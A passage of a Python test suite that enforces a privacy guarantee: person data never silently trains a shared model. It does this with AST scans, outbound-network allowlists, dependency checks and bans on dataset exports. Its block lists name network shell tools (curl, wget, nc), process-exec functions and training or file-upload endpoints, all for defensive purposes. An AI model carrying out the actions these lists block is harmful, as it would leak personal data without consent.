"""PERSON-DATA NEVER TRAINS A SHARED MODEL SILENTLY (3_Engineering.md §7).

Guards the promise with zero database dependency (`road/suite.py --no-database`,
`road/check-fast`) across four fail-closed layers plus live-transport runtime
wire-payload verification and a mutation kill-table:

  * **Invariant A (Whole-Codebase Python AST & TypeScript/HTML Compiler Guard):**
    Scans every non-test Python module under `packages/` (matching
    `Dockerfile:89`'s `COPY packages/ ./packages/`) and `evals/` via `ast`
    (resolving absolute and relative imports including `__init__.py`, aliases,
    local imports, dynamic imports/loaders/reflection/execution, multi-value
    variable environments with `AugAssign` and tuple unpacking, string slicing,
    `bytes.fromhex`, `json.loads`, dict comprehensions, `dict.fromkeys`,
    `setattr`, and `.__doc__`), every non-test TS/TSX/JS/MJS/CJS file in
    `web/src/` via TypeScript's real compiler AST (`web/node_modules/typescript`
    in a single `atexit`-cleaned Node worker), and `web/index.html` via Python's
    `html.parser.HTMLParser`.
  * **Invariant B (Closed Outbound Model-Call & Network Surface Audit):**
    Audits EVERY outbound HTTP / socket / asyncio / anyio / httpcore /
    logging.handlers / multiprocessing / shell-HTTP / model-call site in
    non-test `packages/` and `evals/` against explicit closed allowlists:
      - Only `packages/spine/understand/client.py` may hold `http.client` /
        `socket` for model calls; only `packages/spine/understand/provider.py`
        may import or reference `stream_call`; only
        `packages/spine/understand/router.py` defines `PROVIDERS` and invokes
        `make_anthropic_call` / `make_openai_compat_call`.
      - Non-model outbound seams are pinned: `api/oidc.py` (callable only by
        `api/session.py` via its public functions, never `_fetch`/`_OPENER`),
        `proof/tsa.py` (zero non-test callers in `packages/`),
        `notify/wire_transport.py` (`LOOPBACK == "127.0.0.1"`),
        `operations/alert_port.py` (`AF_UNIX`-only, alias-aware), and
        `evals/tranche/canary62.py` (GET-only `/inference/v1/models` probe with
        no post-init `req` mutations or `build_opener`).
      - Every `router.PROVIDERS` entry and live `router.build_call` ->
        `provider.make_*_call` -> REAL `client.stream_call` wire request
        (patching only `http.client.HTTPConnection`/`HTTPSConnection` at the
        lowest stdlib seam, zero network) is verified against strict header
        allowlists and recursive JSON-body allowlists (including
        `reasoning_effort="medium"`), while `pipeline.py` retains
        `assert_no_person_data` before model calls.
  * **Invariant C (Dependency & Lockfile Guard):**
    Parses `packages/spine/pyproject.toml` (`dependencies`,
    `optional-dependencies`, PEP 735 `dependency-groups`,
    `build-system.requires`, rejecting `dynamic` dependencies and `file://`),
    `road/requirements.txt` (joining `\\` continuations, rejecting non-UTF-8
    coding cookies, `--index-url`/`--extra-index-url`/`--find-links`/`-r`/
    `-c`/`-e`/`file://`/local wheels), `Dockerfile` (shell & exec-form `RUN`,
    global pip flags, `ENV PIP_*`, `npm install`), `web/package.json`
    (`dependencies`, `devDependencies`, `optionalDependencies`,
    `peerDependencies`, `bundledDependencies`, `overrides`, `npm:` aliases,
    URL/VCS/file specs), and `web/package-lock.json` (`packages`, `name`,
    `resolved` tarball URLs).
  * **Invariant D (No Person-Data Dataset Export / Dump Script):**
    Verifies no non-test module in `packages/` or `evals/` writes person-data
    tables (`spine.reports`, `spine.member_contacts`, `spine.memberships`,
    `spine.ai_prose`, `spine.record_requests`, `spine.appeals`,
    `spine.deliveries`, `spine.intake_overflow`, `intake_meta.report_meta`,
    including split table strings) to dataset formats (JSONL, NDJSON, Parquet,
    Arrow, Feather, TFRecord, HuggingFace `Dataset`, CSV/TSV, compressed or
    uncompressed), SQL `COPY ... TO`, or file-write sinks (`open`, `Path.open`,
    `io.open`, `io.FileIO`, `gzip`/`bz2`/`lzma`/`codecs.open`, `write_text`,
    `write_bytes`, `NamedTemporaryFile`, `ZipFile`, `tarfile.open`,
    `sqlite3.connect`), with only the function-scoped TSA `pin.crt` write in
    `packages/spine/worker.py` exempted.

WHAT THIS GUARD CANNOT PROVE (disclosed honestly, never papered over):
  * External provider terms-of-service or contractual zero-data-retention (ZDR)
    agreements enforced outside this codebase (`router.py` records that
    Moonshot trains on inputs by default and is T0-fictional only without a
    written agreement; enforcing a runtime T0 gate on Moonshot is an open
    product follow-up, and this test pins that covenant note in `router.py`).
  * Out-of-repo runtime sidecars, C extensions, or deployment-time proxies.

Fictional data only (`example.edu`). No database (`db_util`) is imported.
"""
from __future__ import annotations

import ast
import atexit
import html.parser
import http.client
import json
import os
import pathlib
import re
import shlex
import shutil
import subprocess
import sys
import tempfile
import tomllib
import unittest
from unittest import mock

REPO = pathlib.Path(__file__).resolve().parents[3]
if str(REPO) not in sys.path:
    sys.path.insert(0, str(REPO))

from packages.spine.understand import client as understand_client  # noqa: E402
from packages.spine.understand import provider as understand_provider  # noqa: E402
from packages.spine.understand import router as understand_router  # noqa: E402
from packages.spine.understand.runs import Prompt  # noqa: E402


# ── Invariant A vocabularies ──────────────────────────────────────────────────

BANNED_PY_LIBRARIES: frozenset[str] = frozenset({
    "torch",
    "pytorch",
    "torchvision",
    "torchaudio",
    "tensorflow",
    "tf",
    "keras",
    "jax",
    "flax",
    "optax",
    "transformers",
    "peft",
    "trl",
    "accelerate",
    "datasets",
    "deepspeed",
    "lightning",
    "pytorch_lightning",
    "sklearn",
    "scikit_learn",
    "xgboost",
    "lightgbm",
    "catboost",
    "wandb",
    "mlflow",
    "neptune",
    "comet_ml",
    "tensorboard",
    "langsmith",
    "langfuse",
    "langchain",
    "langchain_core",
    "langchain_community",
    "langchain_openai",
    "langchain_anthropic",
    "helicone",
    "braintrust",
    "posthog",
    "sentry_sdk",
    "openai",
    "anthropic",
    "google.generativeai",
    "google.genai",
    "vertexai",
    "sagemaker",
    "boto3",
    "botocore",
    "ray",
    "vllm",
    "bitsandbytes",
    "unsloth",
    "axolotl",
    "litellm",
    "dspy",
    "huggingface_hub",
    "onnxruntime",
    "pyarrow",
    "fastparquet",
    "feather",
    "polars",
    "pandas",
    "jsonlines",
})

BANNED_PY_DEPS: frozenset[str] = frozenset({
    name.split(".", 1)[0].replace("-", "_") for name in BANNED_PY_LIBRARIES
} | {
    "pytorch",
    "botocore",
    "sentry_sdk",
    "scikit_learn",
    "pytorch_lightning",
    "google_generativeai",
    "google_genai",
    "google_cloud_aiplatform",
    "comet_ml",
    "huggingface_hub",
    "tensorboardx",
    "keras_core",
    "tf_keras",
    "evaluate",
    "openrlhf",
    "trlx",
    "langchain",
})

BANNED_PY_DEP_PREFIXES: tuple[str, ...] = (
    "langchain_",
    "openai_",
    "anthropic_",
    "transformers_",
    "mlflow_",
    "wandb_",
    "langfuse_",
    "langsmith_",
)

BANNED_JS_PACKAGES: frozenset[str] = frozenset({
    "posthog-js",
    "posthog-node",
    "posthog",
    "langfuse",
    "langfuse-web",
    "langfuse-core",
    "langsmith",
    "helicone",
    "@helicone/helicone",
    "braintrust",
    "wandb",
    "mlflow",
    "@tensorflow/tfjs",
    "@tensorflow/tfjs-node",
    "onnxruntime-web",
    "onnxruntime-node",
    "@xenova/transformers",
    "@huggingface/transformers",
    "@huggingface/inference",
    "openai",
    "@anthropic-ai/sdk",
    "@google/generative-ai",
    "@google/genai",
    "mixpanel-browser",
    "@amplitude/analytics-browser",
    "@segment/analytics-next",
    "@sentry/browser",
    "@sentry/react",
})

BANNED_ENDPOINT_PATTERNS: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("fine-tuning endpoint", re.compile(
        r"(?:^|/|\b)v\d+/fine[_-]tun(?:ing|es?)\b|"
        r"(?:^|/)fine[_-]tun(?:ing|es?)(?:/|\b)|"
        r"\bfine[_-]tun(?:ing|es?)/(?:jobs|models)\b|"
        r"(?:^|/)finetun(?:e|ing)\b",
        re.IGNORECASE)),
    ("provider file-upload endpoint", re.compile(
        r"(?:^|/|\b)v\d+/files(?:/|$|\?|[\"'])|"
        r"(?:^|/)files/upload\b|"
        r"(?:^|/|\b)v\d+/uploads\b",
        re.IGNORECASE)),
    ("provider batch endpoint", re.compile(
        r"(?:^|/|\b)v\d+/(?:messages/)?batches\b",
        re.IGNORECASE)),
    ("tuned-model endpoint", re.compile(
        r"(?:^|/)tunedmodels\b|\btunedmodels/|(?:^|/)tuningjobs\b",
        re.IGNORECASE)),
    ("provider training endpoint", re.compile(
        r"(?:^|/|\b)v\d+/training(?:_jobs|s)?\b|"
        r"(?:^|/)training[_-]jobs\b|"
        r"(?:^|/)train[_-]model\b",
        re.IGNORECASE)),
    ("provider eval/feedback training endpoint", re.compile(
        r"(?:^|/|\b)v\d+/(?:evals|feedback)\b",
        re.IGNORECASE)),
)

BANNED_JS_HOSTS: tuple[str, ...] = (
    "api.openai.com",
    "api.anthropic.com",
    "api.fireworks.ai",
    "api.moonshot.ai",
    "generativelanguage.googleapis.com",
    "us.i.posthog.com",
    "eu.i.posthog.com",
    "app.posthog.com",
    "cloud.langfuse.com",
    "api.smith.langchain.com",
    "oai.helicone.ai",
    "api.wandb.ai",
    "api.braintrust.dev",
)

BANNED_ATTR_CHAINS: tuple[str, ...] = (
    "fine_tuning.jobs",
    "fine_tuning.create",
    "fine_tunes.create",
    "files.create",
    "files.upload",
    "batches.create",
    "tuning_jobs.create",
    "create_tuned_model",
    "createtunedmodel",
    "dataset.from_dict",
    "dataset.from_list",
    "dataset.from_pandas",
    "dataset.from_generator",
    "dataset.from_sql",
    "dataset.from_json",
    "write_parquet",
    "to_parquet",
    "write_feather",
    "to_feather",
    "write_ipc",
    "save_to_disk",
    "push_to_hub",
    "tfrecordwriter",
)

BANNED_IDENTIFIER_TOKENS: frozenset[str] = frozenset({
    "rlhf",
    "sft",
    "dpo",
    "lora",
    "qlora",
    "peft",
    "finetune",
    "finetuning",
    "sfttrainer",
    "dpotrainer",
    "ppotrainer",
    "rlhftrainer",
    "loraconfig",
    "createtunedmodel",
})

BANNED_FULL_IDENTIFIERS: frozenset[str] = frozenset({
    "fine_tune",
    "fine_tuning",
    "fine_tunes",
    "train_model",
    "fit_model",
    "finetune_model",
    "start_training",
    "submit_training_job",
    "upload_training_data",
    "export_training_data",
    "create_tuned_model",
    "createtunedmodel",
    "write_parquet",
    "to_parquet",
    "write_feather",
    "to_feather",
    "write_ipc",
    "save_to_disk",
    "push_to_hub",
    "tfrecordwriter",
})

BANNED_TRAINING_KEYS: frozenset[str] = frozenset({
    "training_file",
    "validation_file",
    "allow_training",
    "train_on_data",
    "opt_in_training",
    "telemetry_opt_in",
    "share_data_for_training",
    "enable_training",
    "data_sharing_opt_in",
    "log_prompts",
    "retain_data_for_training",
})

BANNED_TRAINING_HEADERS: frozenset[str] = frozenset({
    "x-stainless-store",
    "x-openai-data-sharing",
    "x-anthropic-allow-training",
    "x-allow-training",
    "x-train-on-data",
    "x-opt-in-training",
    "x-telemetry-opt-in",
    "x-data-sharing",
    "x-data-retention",
    "helicone-auth",
    "langfuse-public-key",
    "langsmith-api-key",
})

BANNED_PURPOSE_VALUES: frozenset[str] = frozenset({
    "fine-tune",
    "fine_tune",
    "fine-tune-results",
    "batch",
    "evals",
    "assistants",
    "user_data",
})

# ── Invariant B: Closed outbound network & model-call allowlists ──────────────

OUTBOUND_NETWORK_MODULES: frozenset[str] = frozenset({
    "http.client",
    "urllib.request",
    "socket",
    "httpx",
    "httpcore",
    "requests",
    "aiohttp",
    "urllib3",
    "grpc",
    "websockets",
    "websocket",
    "smtplib",
    "ftplib",
    "xmlrpc.client",
    "xmlrpc",
    "pycurl",
    "httplib2",
    "tornado.httpclient",
    "curl_cffi",
    "multiprocessing.connection",
})

PURE_URLLIB_HELPERS: frozenset[str] = frozenset({
    "parse_http_list",
    "parse_keqv_list",
})

BANNED_ASYNCIO_NET_ATTRS: frozenset[str] = frozenset({
    "open_connection",
    "create_connection",
    "create_datagram_endpoint",
    "sock_connect",
    "create_subprocess_shell",
    "create_subprocess_exec",
    "connect_tcp",
    "connect_unix",
    "create_udp_socket",
    "create_connected_udp_socket",
})

BANNED_LOGGING_NET_HANDLERS: frozenset[str] = frozenset({
    "HTTPHandler",
    "SocketHandler",
    "DatagramHandler",
    "SMTPHandler",
    "SysLogHandler",
})

BANNED_DYNAMIC_LOAD_MODULES: frozenset[str] = frozenset({
    "importlib.machinery",
    "pkgutil",
    "pydoc",
    "runpy",
})

DYNAMIC_IMPORT_ATTRS: frozenset[str] = frozenset({
    "import_module",
    "__import__",
    "find_spec",
    "spec_from_file_location",
    "resolve_name",
    "run_module",
    "run_path",
    "reload",
})

BANNED_DYNAMIC_EXEC_CALLS: frozenset[str] = frozenset({
    "exec",
    "eval",
    "compile",
})

BANNED_WILDCARD_IMPORT_MODULES: frozenset[str] = frozenset({
    "importlib",
    "importlib.util",
    "builtins",
    "os",
    "subprocess",
    "socket",
    "http.client",
    "urllib.request",
    "packages.spine.api.oidc",
    "packages.spine.proof.tsa",
})

OS_EXEC_FUNCS: frozenset[str] = frozenset({
    "system",
    "popen",
    "fork",
    "forkpty",
    "posix_spawn",
    "posix_spawnp",
    "execl", "execle", "execlp", "execlpe",
    "execv", "execve", "execvp", "execvpe",
    "spawnl", "spawnle", "spawnlp", "spawnlpe",
    "spawnv", "spawnve", "spawnvp", "spawnvpe",
})

#: Closed positive top-level import allowlist for shipped non-test `packages/`.
#: Sensitive modules (`subprocess`, `socket`, `http`, `urllib`, `shutil`,
#: `sqlite3`, `tempfile`, `importlib`) are gated per-file below — anything NOT
#: in this set or the per-file map fails closed automatically (covering every ML,
#: telemetry, dynamic-loader, native-FFI, pickle/marshal, or network library).
ALLOWED_PACKAGES_TOPLEVEL_IMPORTS: frozenset[str] = frozenset({
    "__future__", "argparse", "base64", "collections", "contextlib", "copy",
    "dataclasses", "datetime", "enum", "fastapi", "fcntl", "functools",
    "hashlib", "hmac", "html", "ipaddress", "json", "logging", "math", "os",
    "packages", "pathlib", "psycopg", "pydantic", "re", "secrets", "signal",
    "starlette", "stat", "sys", "threading", "time", "types", "typing",
    "unicodedata", "uuid", "zoneinfo",
})

#: Closed per-file allowlist for sensitive top-level modules in `packages/`.
ALLOWED_PACKAGES_SENSITIVE_IMPORTS: dict[str, frozenset[str]] = {
    "subprocess": frozenset({
        "packages/spine/proof/tsa.py",
        "packages/spine/proof/verify.py",
        "packages/spine/store/anchor.py",
        "packages/spine/worker.py",
    }),
    "socket": frozenset({
        "packages/spine/understand/client.py",
        "packages/spine/notify/wire_transport.py",
        "packages/spine/operations/alert_port.py",
    }),
    "http": frozenset({
        "packages/spine/api/app.py",          # HTTPStatus enum only
        "packages/spine/understand/client.py",
    }),
    "urllib": frozenset({
        "packages/spine/api/app.py",          # parse_qs + parse_http_list only
        "packages/spine/api/ask_door.py",     # urllib.parse only
        "packages/spine/api/oidc.py",
        "packages/spine/notify/twilio_shape.py",  # urllib.parse only
        "packages/spine/proof/tsa.py",
    }),
    "shutil": frozenset({"packages/spine/proof/tsa.py"}),
    "sqlite3": frozenset({
        "packages/spine/operations/beat_watch.py",
        "packages/spine/triage/handoff_fake.py",
    }),
    "tempfile": frozenset({
        "packages/spine/proof/tsa.py",
        "packages/spine/proof/verify.py",
        "packages/spine/store/anchor.py",
        "packages/spine/worker.py",
    }),
}

#: Closed positive top-level import allowlist for `evals/`.
ALLOWED_EVALS_TOPLEVEL_IMPORTS: frozenset[str] = frozenset({
    "__future__", "argparse", "ast", "collections", "concurrent", "contextlib",
    "dataclasses", "datetime", "decimal", "evals", "fcntl", "fractions",
    "functools", "hashlib", "json", "math", "os", "packages", "pathlib",
    "psycopg", "pydantic", "re", "shlex", "signal", "stat", "statistics",
    "sys", "threading", "time", "types", "typing", "unicodedata", "uuid",
})

#: Closed per-file allowlist for sensitive top-level modules in `evals/`.
ALLOWED_EVALS_SENSITIVE_IMPORTS: dict[str, frozenset[str]] = {
    "subprocess": frozenset({
        "evals/run_evals.py",
        "evals/statespec_shards.py",
        "evals/tranche/canary62.py",
    }),
    "urllib": frozenset({"evals/tranche/canary62.py"}),
    "importlib": frozenset({
        "evals/tranche/honesty.py",
        "evals/tranche/run_tranche.py",
    }),
    "tempfile": frozenset({"evals/tranche/checkpoint.py"}),
}

#: Unconditionally banned runtime introspection / code-synthesis / frame-access attrs.
BANNED_RUNTIME_INTROSPECTION_ATTRS: frozenset[str] = frozenset({
    "_getframe", "_current_frames", "currentframe", "f_builtins",
    "get_objects", "FunctionType", "CodeType",
    "__subclasses__", "__globals__", "__builtins__", "__code__", "__loader__", "__spec__",
    "meta_path", "path_hooks", "breakpoint",
    "getoutput", "getstatusoutput",
    "FileHandler", "RotatingFileHandler", "TimedRotatingFileHandler", "WatchedFileHandler",
})

#: Package-parent modules that must never be imported as bare parents (prevents
#: transitive `from packages.spine import api; api.oidc._fetch(...)`).
BANNED_PACKAGE_PARENT_IMPORTS: frozenset[str] = frozenset({
    "packages.spine.api",
    "packages.spine.proof",
    "packages.spine.understand",
    "packages.spine.notify",
})

#: Closed positive allowlist of bare npm packages `web/src/` may import (matches
#: `web/package.json` runtime `dependencies`).
ALLOWED_WEB_IMPORTS: frozenset[str] = frozenset({
    "react",
    "react-dom",
    "@tanstack/react-router",
})

#: Closed positive allowlist of `"scripts"` keys in `web/package.json` (bans
#: lifecycle hooks like `preinstall`/`install`/`postinstall`/`prepare`).
ALLOWED_WEB_SCRIPT_KEYS: frozenset[str] = frozenset({
    "dev", "build", "preview", "test",
})

ALLOWED_SPINE_OUTBOUND_MODULES: dict[str, frozenset[str]] = {
    "packages/spine/understand/client.py": frozenset({"http.client", "socket"}),
    "packages/spine/api/oidc.py": frozenset({"urllib.request"}),
    "packages/spine/proof/tsa.py": frozenset({"urllib.request"}),
    "packages/spine/notify/wire_transport.py": frozenset({"socket"}),
    "packages/spine/operations/alert_port.py": frozenset({"socket"}),
}

ALLOWED_EVALS_OUTBOUND_MODULES: dict[str, frozenset[str]] = {
    "evals/tranche/canary62.py": frozenset({"urllib.request"}),
}

ALLOWED_STREAM_CALL_MODULES: frozenset[str] = frozenset({
    "packages/spine/understand/client.py",
    "packages/spine/understand/provider.py",
})

ALLOWED_PROVIDER_FACTORY_MODULES: frozenset[str] = frozenset({
    "packages/spine/understand/provider.py",
    "packages/spine/understand/router.py",
})

#: P0-3: non-model outbound HTTP seams pinned to their exact audited callers.
ALLOWED_OIDC_MODULES: frozenset[str] = frozenset({
    "packages/spine/api/oidc.py",
    "packages/spine/api/session.py",
})
ALLOWED_TSA_MODULES: frozenset[str] = frozenset({
    "packages/spine/proof/tsa.py",
})

ALLOWED_EVALS_SPEC_FROM_FILE: dict[str, frozenset[str]] = {
    "evals/tranche/honesty.py": frozenset({"corpus_harness_seam"}),
    "evals/tranche/run_tranche.py": frozenset({"corpus_harness_seam"}),
}

ALLOWED_EVALS_DATASET_LITERALS: dict[str, frozenset[str]] = {
    "evals/statespec_shards.py": frozenset({"suite_weights.tsv"}),
}

ALLOWED_MODEL_INFERENCE_PATHS: frozenset[str] = frozenset({
    "/v1/messages",
    "/v1/chat/completions",
    "/inference/v1/chat/completions",
})

ALLOWED_PROVIDER_SPECS: dict[str, tuple[str, int, str, str]] = {
    "anthropic": ("api.anthropic.com", 443, "/v1/messages", "anthropic"),
    "moonshot": ("api.moonshot.ai", 443, "/v1/chat/completions", "openai_compat"),
    "fireworks": ("api.fireworks.ai", 443, "/inference/v1/chat/completions", "openai_compat"),
}

ALLOWED_ANTHROPIC_HEADER_KEYS: frozenset[str] = frozenset({
    "x-api-key", "anthropic-version", "content-type", "accept",
})
ALLOWED_OPENAI_COMPAT_HEADER_KEYS: frozenset[str] = frozenset({
    "authorization", "content-type", "accept",
})

ALLOWED_ANTHROPIC_BODY_KEYS: frozenset[str] = frozenset({
    "model", "max_tokens", "stream", "messages", "system",
})
ALLOWED_OPENAI_COMPAT_BODY_KEYS: frozenset[str] = frozenset({
    "model", "max_completion_tokens", "stream", "stream_options",
    "messages", "reasoning_effort",
})

SHELL_HTTP_BINARIES: frozenset[str] = frozenset({
    "curl", "wget", "http", "httpie", "xh", "nc", "ncat",
})

# ── Invariant D: Person-data tables & dataset export primitives ───────────────

PERSON_DATA_TABLES: tuple[str, ...] = (
    "spine.reports",
    "spine.member_contacts",
    "spine.memberships",
    "spine.ai_prose",
    "spine.record_requests",
    "spine.appeals",
    "spine.deliveries",
    "spine.intake_overflow",
    "intake_meta.report_meta",
)

DATASET_EXTENSIONS: tuple[str, ...] = (
    ".jsonl",
    ".ndjson",
    ".parquet",
    ".arrow",
    ".feather",
    ".tfrecord",
    ".csv",
    ".tsv",
)

_SQL_COPY_TO_RE = re.compile(r"\bCOPY\b[\s\S]{0,160}\bTO\b", re.IGNORECASE)
_COMPRESSION_SUFFIX_RE = r"(?:\.(?:gz|zst|bz2|xz|zip))?"


# ── Helpers: AST analysis & multi-value string/alias resolution ───────────────

def _split_identifier_tokens(ident: str) -> list[str]:
    """Split `snake_case` and `CamelCase` into lowercase semantic tokens."""
    parts: list[str] = []
    for chunk in ident.split("_"):
        if not chunk:
            continue
        for piece in re.findall(r"[A-Z]+(?=[A-Z][a-z]|\d|$)|[A-Z]?[a-z]+|\d+", chunk):
            parts.append(piece.lower())
    return parts


def _docstring_nodes(tree: ast.AST) -> set[int]:
    """Node ids of bare module/class/function docstrings (prose, not code)."""
    ids: set[int] = set()
    for node in ast.walk(tree):
        if isinstance(node, (ast.Module, ast.ClassDef, ast.FunctionDef, ast.AsyncFunctionDef)):
            if (node.body
                    and isinstance(node.body[0], ast.Expr)
                    and isinstance(node.body[0].value, ast.Constant)
                    and isinstance(node.body[0].value.value, str)):
                ids.add(id(node.body[0].value))
    return ids


def _resolve_relative_module(relpath: str, module: str | None, level: int) -> str:
    """Resolve `from .foo import bar` (`level > 0`) to a dotted module path.

    Handles both regular modules (`pkg/sub/mod.py`) and package initializers
    (`pkg/sub/__init__.py`): in both cases the containing package is `parts[:-1]`,
    and `level == 1` stays inside that package (`up = level - 1`).
    """
    if level <= 0:
        return module or ""
    parts = list(pathlib.PurePosixPath(relpath).with_suffix("").parts)
    pkg_parts = parts[:-1] if parts else []
    up = level - 1
    if up > 0:
        base = pkg_parts[:-up] if up <= len(pkg_parts) else []
    else:
        base = pkg_parts
    if module:
        return ".".join(base + module.split("."))
    return ".".join(base)


def _cap_set(values: set[str], limit: int = 32) -> set[str]:
    if len(values) <= limit:
        return values
    return set(sorted(values)[:limit])


def _collect_string_env(tree: ast.AST) -> dict[str, set[str]]:
    """Collect ALL statically assigned string values per variable (`var -> set[str]`).

    Handles `Assign` (including multi-element tuple/list unpacking), `AnnAssign`,
    `AugAssign` (`+=`), and `NamedExpr` (`:=`). Storing a set prevents a later
    benign assignment from erasing an earlier sensitive one.
    """
    env: dict[str, set[str]] = {}

    def _record(name: str, vals: set[str]) -> bool:
        if not vals:
            return False
        bucket = env.setdefault(name, set())
        before = len(bucket)
        bucket.update(vals)
        if len(bucket) > 32:
            env[name] = _cap_set(bucket, 32)
        return len(env[name]) != before

    def _bind_target(tgt: ast.AST, val_node: ast.AST) -> bool:
        changed = False
        if isinstance(tgt, ast.Name):
            changed |= _record(tgt.id, _resolve_strings(val_node, env))
        elif isinstance(tgt, (ast.Tuple, ast.List)) and isinstance(val_node, (ast.Tuple, ast.List)):
            for t_elt, v_elt in zip(tgt.elts, val_node.elts):
                changed |= _bind_target(t_elt, v_elt)
        return changed

    # First collect ordinary assignments (`Assign`, `AnnAssign`, `NamedExpr`)
    # to a fixed point, then apply `AugAssign` (`+=`) once each in source order
    # so chained `p = '/v1/fi'; p += 'ne_tun'; p += 'ing/jobs'` accumulates
    # cleanly without self-multiplying across iterations.
    all_nodes = list(ast.walk(tree))
    for _ in range(3):
        changed = False
        for node in all_nodes:
            if isinstance(node, ast.Assign):
                for tgt in node.targets:
                    changed |= _bind_target(tgt, node.value)
            elif isinstance(node, ast.AnnAssign) and node.value is not None:
                changed |= _bind_target(node.target, node.value)
            elif isinstance(node, ast.NamedExpr):
                changed |= _bind_target(node.target, node.value)
        if not changed:
            break

    aug_nodes = sorted(
        (n for n in all_nodes if isinstance(n, ast.AugAssign) and isinstance(n.op, ast.Add) and isinstance(n.target, ast.Name)),
        key=lambda n: (getattr(n, "lineno", 0), getattr(n, "col_offset", 0)),
    )
    for node in aug_nodes:
        rhs = _resolve_strings(node.value, env)
        if rhs:
            prev = set(env.get(node.target.id, set()))
            combined = _cap_set({p + r for p in prev for r in rhs} | rhs)
            _record(node.target.id, combined)
    return env


def _const_int(node: ast.AST | None) -> int | None:
    if node is None:
        return None
    if isinstance(node, ast.Constant) and isinstance(node.value, int) and not isinstance(node.value, bool):
        return node.value
    if isinstance(node, ast.UnaryOp) and isinstance(node.op, ast.USub):
        inner = _const_int(node.operand)
        return -inner if inner is not None else None
    return None


def _resolve_strings(node: ast.AST | None, env: dict[str, set[str]]) -> set[str]:
    """Resolve all statically derivable string/bytes values of an AST node."""
    if node is None:
        return set()
    if isinstance(node, ast.Constant):
        if isinstance(node.value, str):
            return {node.value}
        if isinstance(node.value, bytes):
            return {node.value.decode("utf-8", "replace")}
        return set()
    if isinstance(node, ast.Name):
        return set(env.get(node.id, set()))
    if isinstance(node, ast.Subscript):
        bases = _resolve_strings(node.value, env)
        if bases:
            if isinstance(node.slice, ast.Slice):
                lo = _const_int(node.slice.lower)
                hi = _const_int(node.slice.upper)
                step = _const_int(node.slice.step)
                if (node.slice.lower is None or lo is not None) and (
                    node.slice.upper is None or hi is not None
                ) and (node.slice.step is None or (step is not None and step != 0)):
                    return _cap_set({b[lo:hi:step] for b in bases})
            else:
                idx = _const_int(node.slice)
                if idx is not None:
                    out = set()
                    for b in bases:
                        try:
                            out.add(b[idx])
                        except IndexError:
                            pass
                    return out
        return set()
    if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Add):
        lefts = _resolve_strings(node.left, env)
        rights = _resolve_strings(node.right, env)
        if lefts and rights:
            return _cap_set({l + r for l in lefts for r in rights})
        if lefts:
            return _cap_set({l + "{}" for l in lefts})
        if rights:
            return _cap_set({"{}" + r for r in rights})
        return set()
    if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Mod):
        tmpls = _resolve_strings(node.left, env)
        if not tmpls:
            return set()
        out: set[str] = set()
        if isinstance(node.right, ast.Tuple):
            elem_sets = [_resolve_strings(e, env) or {"{}"} for e in node.right.elts]
            combos = [()]
            for es in elem_sets:
                combos = [c + (v,) for c in combos for v in sorted(es)][:32]
            for tmpl in tmpls:
                for combo in combos:
                    try:
                        out.add(tmpl % combo)
                    except (TypeError, ValueError):
                        out.add(tmpl + "".join(combo))
            return _cap_set(out)
        rhs = _resolve_strings(node.right, env) or {"{}"}
        for tmpl in tmpls:
            for r in rhs:
                try:
                    out.add(tmpl % r)
                except (TypeError, ValueError):
                    out.add(tmpl + r)
        return _cap_set(out)
    if isinstance(node, ast.JoinedStr):
        acc = [""]
        for val in node.values:
            if isinstance(val, ast.Constant) and isinstance(val.value, str):
                acc = [a + val.value for a in acc]
            elif isinstance(val, ast.FormattedValue):
                pieces = sorted(_resolve_strings(val.value, env) or {"{}"})
                acc = [a + p for a in acc for p in pieces][:32]
        return set(acc)
    if isinstance(node, ast.Call):
        callee = _dotted_name(node.func) or ""
        # sep.join([...])
        if isinstance(node.func, ast.Attribute) and node.func.attr == "join" and len(node.args) == 1:
            seps = _resolve_strings(node.func.value, env)
            arg = node.args[0]
            if seps and isinstance(arg, (ast.List, ast.Tuple)):
                elem_sets = [_resolve_strings(e, env) for e in arg.elts]
                if all(elem_sets):
                    combos = [[]]
                    for es in elem_sets:
                        combos = [c + [v] for c in combos for v in sorted(es)][:32]
                    return _cap_set({s.join(c) for s in seps for c in combos})
        # "...".format(...)
        if isinstance(node.func, ast.Attribute) and node.func.attr == "format":
            tmpls = _resolve_strings(node.func.value, env)
            if tmpls:
                pos = [next(iter(sorted(_resolve_strings(a, env))), "{}") for a in node.args]
                kw = {k.arg: next(iter(sorted(_resolve_strings(k.value, env))), "{}")
                      for k in node.keywords if k.arg}
                out = set()
                for tmpl in tmpls:
                    try:
                        out.add(tmpl.format(*pos, **kw))
                    except (IndexError, KeyError, ValueError):
                        out.add(tmpl + "".join(pos) + "".join(kw.values()))
                return _cap_set(out)
        # "...".replace(old, new)
        if isinstance(node.func, ast.Attribute) and node.func.attr == "replace" and len(node.args) >= 2:
            bases = _resolve_strings(node.func.value, env)
            olds = _resolve_strings(node.args[0], env)
            news = _resolve_strings(node.args[1], env)
            if bases and olds and news:
                return _cap_set({b.replace(o, n) for b in bases for o in olds for n in news})
        # bytes.fromhex("...").decode()
        if callee == "bytes.fromhex" and len(node.args) == 1:
            out = set()
            for hx in _resolve_strings(node.args[0], env):
                try:
                    out.add(bytes.fromhex(hx).decode("utf-8", "replace"))
                except ValueError:
                    pass
            return out
        if isinstance(node.func, ast.Attribute) and node.func.attr == "decode":
            return _resolve_strings(node.func.value, env)
        # urljoin(base, rel)
        if callee == "urljoin" or callee.endswith(".urljoin"):
            if len(node.args) >= 2:
                bases = _resolve_strings(node.args[0], env) or {"https://example.edu/"}
                rels = _resolve_strings(node.args[1], env)
                if rels:
                    return _cap_set({b.rstrip("/") + "/" + r.lstrip("/") for b in bases for r in rels})
        # chr(N)
        if callee == "chr" and len(node.args) == 1:
            code = _const_int(node.args[0])
            if code is not None:
                try:
                    return {chr(code)}
                except ValueError:
                    return set()
    return set()


def _dotted_name(node: ast.AST) -> str | None:
    """Return `a.b.c` for nested `ast.Attribute` / `ast.Name` expressions."""
    if isinstance(node, ast.Name):
        return node.id
    if isinstance(node, ast.Attribute):
        prefix = _dotted_name(node.value)
        return f"{prefix}.{node.attr}" if prefix else node.attr
    return None


def _is_banned_library(module_name: str) -> str | None:
    """Return matching banned library name if `module_name` belongs to one."""
    norm = module_name.strip().lower().replace("-", "_")
    if not norm:
        return None
    for banned in BANNED_PY_LIBRARIES:
        b_norm = banned.lower().replace("-", "_")
        if norm == b_norm or norm.startswith(b_norm + "."):
            return banned
    root = norm.split(".", 1)[0]
